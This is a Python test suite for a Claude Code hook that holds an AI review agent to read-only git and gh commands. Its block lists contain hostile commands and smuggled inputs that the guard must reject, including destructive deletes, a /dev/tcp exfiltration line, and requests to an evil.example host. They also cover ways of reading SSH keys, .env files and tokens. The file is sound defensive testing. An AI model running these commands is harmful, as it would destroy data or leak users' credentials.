import importlib.util
import io
import json
import subprocess
import sys
import tempfile
import unittest
from contextlib import redirect_stderr
from pathlib import Path
from unittest import mock

GUARD = Path(__file__).resolve().parent.parent / "claude" / "hooks" / "review_guard.py"

ALLOWED = [
    # git
    "git status -sb", "git diff origin/main...HEAD", 'git -C "/a b/repo" log --oneline -n 20', "git log -p -U10",
    "git show abc123:src/app.py", "git show 'origin/main:CLAUDE.md'", "git blame -L 10,20 abc123 -- a.py",
    "git blame -C a.py", "git grep -n 'def total(' abc123 -- '*.py'", "git grep -c foo abc123", "git grep -eFOO",
    "git grep -C3 foo", "git ls-files", "git ls-tree -r --name-only abc123", "git cat-file -p abc123",
    "git rev-parse HEAD^{tree}", "git rev-parse HEAD@{1}..HEAD@{0}", "git merge-base --is-ancestor abc def",
    "git diff --stat --text abc..def", "git diff --no-ext-diff --no-textconv", "git log -c -1",
    "git diff HEAD -- src/*.py", "git fetch origin pull/12/head", "git fetch --quiet origin main",
    "git fetch origin feat/x-1.2", "git fetch origin main 2>&1",
    # gh
    "gh pr view 3", "gh pr view 3 --json title,body,headRefOid -q '.headRefOid'", "gh pr diff 3 -R o/r",
    "gh pr checks 3", "gh pr list --state open", "gh run view 99 --log-failed", "gh run list -w ci.yml",
    "gh repo view o/r --json defaultBranchRef", "gh api repos/o/r/pulls/3/comments",
    "gh api repos/{owner}/{repo}/pulls/3 --paginate --jq '.[] | .body'",
    "gh api 'repos/o/r/contents/a.py?ref=abc' -H 'Accept: application/vnd.github.raw'",
    "gh api --include /repos/o/r",
    # filters, lists and redirections
    "gh pr diff 3 | head -n 100", "gh pr diff 3 | grep -c '^+' | tr -d ' '", "gh pr diff 3 |& tail -5",
    "cd /tmp/x && git status; git log -1 || echo none", "cd /tmp/x\ngit status", "git log \\\n  -1",
    "cat a.py 2>/dev/null", "ls -la >/dev/null 2>&1", "git status >>/dev/null", "git status &>/dev/null",
    "git status > /dev/null", "ls *.py", "git log -1;", "wc -l a.py | cut -d' ' -f1",
    # quoting
    "gh pr view 3 --json files | jq -r '.files[] | select(.additions > 0) | $x.path'",
    "jq -n '{a, b} | (.a)'", "grep -E 'a|b(c)$' a.py", 'grep "end$" a.py', 'grep -E "(a|b)" a.py',
    "grep 'x; rm -rf /' a.py", "echo '$(rm -rf /) `id` > x'", "echo \\$HOME \\`id\\` \\; \\>", 'echo "\\$(id)"',
    'git log --grep="fix: a > b" -1', "echo a#b",
]

BLOCKED = [
    # anything else
    "rm -rf /", "python3 -c 'print(1)'", "python -m pytest", "pytest", "make test", "npm test", "./run.sh",
    "sh -c 'git status'", "bash x.sh", "eval git status", "env git status", "xargs rm", "find . -delete",
    "sed -i s/a/b/ x", "awk '{system(\"id\")}'", "tee x", "sort -o x y", "curl http://x", "/usr/bin/git status",
    "command git status", "sudo ls", "source x", ". x", "if true; then ls; fi", "{ ls; }", "! git status",
    "ls && rm x", "ls; rm x", "ls | sh", "ls || touch x", "ls\nrm x", "ls |\n rm x",
    # git subcommands and global options
    "git", "git push", "git commit -m x", "git checkout main", "git switch main", "git reset --hard",
    "git merge x", "git rebase x", "git pull", "git clean -fd", "git branch -D x", "git tag x", "git stash",
    "git config user.name x", "git remote add x y", "git apply x", "git worktree add x", "git add a",
    "git -c core.pager=id log", "git -ccore.pager=id log", "git --exec-path=/tmp log", "git --no-pager log",
    "git --git-dir=/x status", "git -C /x -c a=b status", "git -C /x push",
    # git options that write or run
    "git diff --output=x", "git log --output x", "git diff --outpu=x", "git show --o=x", "git diff '--output=x'",
    "git diff --out\\put=x", "git log --grep -- --output=x", "git diff --ext-diff", "git log --ext",
    "git log --textconv", "git cat-file --textc a:b", "git cat-file --filters a:b", "git cat-file --filter a:b",
    "git grep -O x", "git grep -Ovim x", "git grep -nO x", "git grep --open-files-in-pager=vim x",
    "git grep --op x", "git fetch --upload-pack=id origin main",
    # fetch forms
    "git fetch", "git fetch origin", "git fetch --all", "git fetch origin main:main", "git fetch origin +main",
    "git fetch origin :x", "git fetch origin pull/1/head:pr", "git fetch upstream main", "git fetch /tmp/r main",
    "git fetch ext::id main", "git fetch origin -f", "git fetch --force origin main", "git fetch origin a b",
    "git fetch origin main --quiet", "git fetch --prune origin main",
    # gh
    "gh", "gh pr merge 3", "gh pr review 3 --approve", "gh pr comment 3 -b x", "gh pr create", "gh pr close 3",
    "gh pr checkout 3", "gh pr edit 3", "gh repo delete x", "gh repo clone x", "gh run rerun 1",
    "gh run download 1", "gh run cancel 1", "gh auth token", "gh auth status -t", "gh alias set x y",
    "gh extension install x", "gh issue create", "gh -R o/r pr view 3", "gh pr view 3 --web", "gh pr view 3 -w",
    "gh pr view 3 -cw", "gh run view 1 -w",
    # gh api
    "gh api -X POST repos/o/r", "gh api -XDELETE repos/o/r", "gh api repos/o/r --method=PATCH",
    "gh api repos/o/r --method GET", "gh api -iXPOST repos/o/r", "gh api repos/o/r -f body=x",
    "gh api repos/o/r -fbody=x", "gh api repos/o/r -F a=@/etc/passwd", "gh api repos/o/r --field a=b",
    "gh api repos/o/r --field=a=b", "gh api repos/o/r --raw-field a=b", "gh api repos/o/r --input x",
    "gh api repos/o/r --input=x", "gh api graphql", "gh api /graphql -q .", "gh api ./graphql",
    "gh api repos/../graphql", "gh api --hostname evil.example repos/o/r", "gh api --hostname=evil.example x",
    "gh api https://evil.example/x", "gh api repos/o/r -H 'X-HTTP-Method-Override: DELETE'", "gh api",
    "gh api repos/o/r repos/o/s", "gh api repos/o/r --cache 1h",
    # assignments and variables
    "FOO=1 git status", "GIT_EXTERNAL_DIFF=id git diff", "GIT_PAGER=id git log", "PATH=/tmp ls", "A=1",
    "ls; A=1 ls", "echo $HOME", 'echo "$GITHUB_TOKEN"', "echo ${A:=b}", "git diff $'--output=x'",
    'git diff $"--output=x"', "echo $[1+1]", "git log $=X",
    # substitution
    "echo $(id)", 'echo "$(id)"', "echo `id`", 'echo "`id`"', "git log $(echo --output=x)", "cat <(id)",
    "cat >(id)", "cat =(id)", "ls *(e:'id':)", "(ls)", "echo $((1+1))",
    "echo \"$\\\n(id)\"", "echo $\\\nHOME", "echo \"$\\\n{HOME}\"",
    # redirections
    "git log > x", "git log >x", "git log >> x", "git log 2>x", "git log &> x", "git log >& x", "git log >| x",
    "git log >! x", "git log >/dev/null >x", "git log > /dev/null/../x", "git log >/dev/nullx",
    "git log 2>&1x", "git log 1>&2", "git log >", "git log > ; ls", "cat < x", "cat <<EOF\nx\nEOF",
    "cat <<< x", "echo x >/dev/tcp/evil/80",
    # expansion tricks
    "git diff --{output=x,stat}", "git diff {--stat,--output=x}", "git diff {--output=x,{}}", "echo {1..3}",
    "git diff *", "git diff -- ?x", "git log -*", "git grep x [a-z]*",
    # parsing tricks
    "echo a # '\ngit push\necho '", "ls & rm x", "ls &", "git status\r", "git status\x0bx", "echo \\",
    "echo 'unterminated", 'echo "unterminated', "echo \"a\\\\\" ; rm x", "echo a\\\\;rm x",
]


def load_guard():
    spec = importlib.util.spec_from_file_location("review_guard", GUARD)
    module = importlib.util.module_from_spec(spec)
    # No __pycache__ next to the hook: that folder is what gets installed.
    with mock.patch.object(sys, "dont_write_bytecode", True):
        spec.loader.exec_module(module)
    return module


REVIEW_GUARD = load_guard()


def payload(command):
    return json.dumps({"tool_input": {"command": command}})


def run(stdin):
    """Call the hook in this process: one interpreter per case is far too slow."""
    with mock.patch.object(sys, "stdin", io.StringIO(stdin)), redirect_stderr(io.StringIO()):
        return REVIEW_GUARD.main()


def run_process(stdin, guard=GUARD):
    """Run the hook as Claude Code does, to check the real exit code."""
    return subprocess.run([sys.executable, "-I", str(guard)], input=stdin, text=True, capture_output=True).returncode


class ReviewGuardTest(unittest.TestCase):
    def test_allowed(self):
        for command in ALLOWED:
            with self.subTest(command=command):
                self.assertEqual(run(payload(command)), 0)

    def test_blocked(self):
        for command in BLOCKED:
            with self.subTest(command=command):
                self.assertEqual(run(payload(command)), 2)

    def test_fails_closed_on_bad_input(self):
        for stdin in ("not json", "{}", '{"tool_input": {}}', payload(None), payload(["ls"])):
            with self.subTest(stdin=stdin):
                self.assertEqual(run(stdin), 2)

    def test_exit_codes_of_the_real_process(self):
        with tempfile.TemporaryDirectory() as folder:
            link = Path(folder) / "review_guard.py"
            link.symlink_to(GUARD)
            for guard in (GUARD, link):
                for stdin, code in ((payload("git status"), 0), (payload("git push"), 2), ("not json", 2)):
                    with self.subTest(guard=str(guard), stdin=stdin):
                        self.assertEqual(run_process(stdin, guard), code)


PRIVATE_BLOCKED = [
    # plain, relative and disguised paths
    "cat {home}/.ssh/id", "cat ~/.ssh/id", "cat '~/.ssh/id'", "cat ../.ssh/id", "cat ./../../home/.ssh/id",
    "cat .github/../../.ssh/id", "head ~/.netrc", "tail -n 1 ~/.aws/credentials", "wc -c ~/.config/tool/token",
    "cut -c1- ~/.codex/auth", "cat ~/.claude/settings.json", "cat ~/.claude/CLAUDE.md", "cat ~/Library/secret",
    "cat -- ~/.ssh/id", "ls ~/.ssh", "ls -la ~/.aws", "cat .. /dev/null ~/.netrc",
    # expansions
    "cat ~+/.env", "cat ~root/.profile", "cat =cat", "cat ~/.s*/id", "cat ~/.ss?/id", "cat ~/[.]ssh/id",
    "cat ~/*/id", "cat ../.*/id", "cat ~/**/id", "echo ~/.ssh/*", "ls ~/.aws/*", "cat ~/.ssh/i*", "cat .en*",
    # cd first
    "cd ~/.ssh && cat id", "cd ~ && cat .ssh/id", "cd && cat .netrc", "cd ..; cat .ssh/id", "cd -P .. && cat .netrc",
    "cd .. | cat .netrc", "cd /nope || cat .env", "cd -", "cd a b", "cd ~/.aws",
    # links
    "cat link-to-key", "cat link-dir/id", "cat link-env", "ls link-dir", "cat link-dir/../.netrc",
    # .env files, also inside the repository
    "cat .env", "cat config/prod.env", "head .env.local", "grep KEY .env", "cat *env",
    # grep, ls and wc features that reach other files
    "grep -r KEY .", "grep -R KEY ~", "grep -nr KEY .", "grep --recur KEY .", "grep -d recurse KEY .",
    "grep --directories=recurse KEY .", "grep KEY . -r", "grep -e KEY ~/.netrc", "grep -f ~/.netrc a.py",
    "grep -f~/.netrc a.py", "grep --file=~/.netrc a.py", "grep --file ~/.netrc a.py", "grep . a.py ~/.netrc",
    "grep --exclude-from ~/.netrc x a.py", "grep -f -e ~/.netrc", "grep -- -e ~/.netrc",
    "grep -ie KEY ~/.netrc", "grep --regexp KEY ~/.netrc", "ls -R ~", "ls -laR .", "ls --recursive", "wc --files0-from=a.py",
    "wc --files0=a.py",
    # jq
    "jq -n env", "jq -n '$ ENV'", "jq -n 'include#c\\n\"x\"; 1'", "jq -n 'env.TOKEN'", "jq -n '$ENV'", "jq -n '\"\\(env)\"'", "jq -n '1|env'", "jq -n '{{env}}'",
    "jq -n 'include \"x\"; 1'", "jq -n 'import \"x\" as y; 1'", "jq -f a.py", "jq -nf a.py",
    "jq --rawfile k ~/.netrc -n '$k'", "jq --slurpfile k ~/.netrc -n '$k'", "jq -L ~/.ssh -n 1",
    "jq . ~/.netrc", "jq --arg a b . ~/.netrc", "gh pr view 3 --json title -q env", "gh pr view 3 --json title -qenv",
    "gh api repos/o/r --jq env.GH_TOKEN", "gh api repos/o/r --jq='$ENV'", "gh run view 1 --json jobs --jq env",
    # git reading files directly
    "git diff --no-index /dev/null ~/.netrc", "git diff --no-ind /dev/null a.py", "git diff /dev/null ~/.netrc",
    "git diff /dev/null ../.netrc", "git diff /dev/null .env", "git diff /dev/null link-to-key",
    "git -C ~/.ssh diff /dev/null id", "git -C ~ diff /dev/null .netrc", "git -C .. diff /dev/null .netrc",
    "git -C ~/.config/tool log", "git grep --no-index KEY ~", "git grep --untracked KEY", "git grep -f ~/.netrc",
    "git grep -f~/.netrc", "git blame --contents ~/.netrc a.py", "git blame --contents=~/.netrc a.py",
    "git blame -S ~/.netrc a.py", "git blame --ignore-revs-file ~/.netrc a.py",
    "git log --pathspec-from-file=~/.netrc",
    # other routes to the environment
    "cat /proc/self/environ",
]

# The same files, only where the file system ignores case (macOS).
PRIVATE_BLOCKED_ANY_CASE = ["cat ~/.SSH/id", "cat ~/library/secret", "cat .ENV"]

PRIVATE_ALLOWED = [
    "cat a.py", "cat {repo}/a.py", "cat .github/workflows/ci.yml", "ls .github", "ls -la", "ls ~", "ls -a ~",
    "cat .env.example", "cat config/app.env.sample", "cat ~/plain.txt", "cd ~/repo && cat a.py",
    "cat .github/*/*.yml", "cat *.py", "cd config && cat ../a.py", "grep '\\.env' a.py", "grep -n '~/.ssh' a.py",
    "grep -c -e .env a.py", "grep --regexp .env a.py", "jq .env a.py", "jq -r '.a.env, .\"env\"' a.py", "git show HEAD:a.py",
    "git diff main -- a.py .github", "git -C ~/repo log --oneline", "git grep -n 'process.env' HEAD",
    "cat /etc/hosts 2>/dev/null", "git diff /dev/null a.py", "echo ~/.ssh",
]


class PrivateFilesTest(unittest.TestCase):
    def setUp(self):
        temporary = tempfile.TemporaryDirectory()
        self.addCleanup(temporary.cleanup)
        self.home = Path(temporary.name).resolve() / "home"
        self.repo = self.home / "repo"
        for name in (".ssh/id", ".netrc", ".aws/credentials", ".config/tool/token", ".codex/auth",
                     ".claude/settings.json", ".claude/CLAUDE.md", "Library/secret", "plain.txt",
                     ".claude/projects/p/session/tool-results/out.txt", ".claude/projects/p/session.jsonl",
                     ".claude/projects/p/other/tool-results/out.txt",
                     "repo/.git/HEAD", "repo/a.py", "repo/.env", "repo/.env.local", "repo/.env.example",
                     "repo/config/prod.env", "repo/config/app.env.sample", "repo/.github/workflows/ci.yml",
                     ".dotfiles/.git/HEAD", ".dotfiles/a.py", ".dotfiles/.env"):
            self.write(name)
        (self.repo / "link-to-key").symlink_to(self.home / ".ssh" / "id")
        (self.repo / "link-dir").symlink_to(self.home / ".ssh")
        (self.repo / "link-env").symlink_to(".env")
        patcher = mock.patch.dict("os.environ", {"HOME": str(self.home)})
        patcher.start()
        self.addCleanup(patcher.stop)

    def write(self, name):
        path = self.home / name
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text("x")

    def call(self, tool, value, cwd=None):
        key = "file_path" if tool == "Read" else "command"
        value = value.format(home=self.home, repo=self.repo)
        return run(json.dumps({"tool_name": tool, "tool_input": {key: value}, "cwd": str(cwd or self.repo),
                               "transcript_path": str(self.home / ".claude/projects/p/session.jsonl")}))

    def test_private_files_are_blocked(self):
        ignores_case = (self.home / ".SSH").exists()
        for command in PRIVATE_BLOCKED + (PRIVATE_BLOCKED_ANY_CASE if ignores_case else []):
            with self.subTest(command=command):
                self.assertEqual(self.call("Bash", command), 2)

    def test_repository_and_ordinary_files_are_allowed(self):
        for command in PRIVATE_ALLOWED:
            with self.subTest(command=command):
                self.assertEqual(self.call("Bash", command), 0)

    def test_read_tool(self):
        for path in ("{home}/.ssh/id", "~/.netrc", "{repo}/.env", "{repo}/link-to-key", "{repo}/link-dir/id",
                     "{repo}/../.aws/credentials", "{home}/Library/secret", ".env",
                     "{home}/.claude/projects/p/session.jsonl",
                     "{home}/.claude/projects/p/other/tool-results/out.txt",
                     "{home}/.claude/projects/p/session/tool-results/../../session.jsonl"):
            with self.subTest(path=path):
                self.assertEqual(self.call("Read", path), 2)
        for path in ("{repo}/a.py", "{repo}/.github/workflows/ci.yml", "{repo}/.env.example",
                     "{home}/.claude/projects/p/session/tool-results/out.txt"):
            with self.subTest(path=path):
                self.assertEqual(self.call("Read", path), 0)

    def test_a_repository_in_a_hidden_home_folder_stays_readable(self):
        dotfiles = self.home / ".dotfiles"
        self.assertEqual(self.call("Bash", "cat a.py", dotfiles), 0)
        for command in ("cat .env", "cat ~/.netrc", "cat ../.ssh/id"):
            with self.subTest(command=command):
                self.assertEqual(self.call("Bash", command, dotfiles), 2)
        self.write(".claude/.git/HEAD")
        self.assertEqual(self.call("Bash", "cat settings.json", self.home / ".claude"), 2)

    def test_unknown_tools_and_missing_paths_are_blocked(self):
        for tool in ("Write", "Grep"):
            self.assertEqual(self.call(tool, "{repo}/a.py"), 2)
        self.assertEqual(self.call("Read", ""), 2)


if __name__ == "__main__":
    unittest.main()
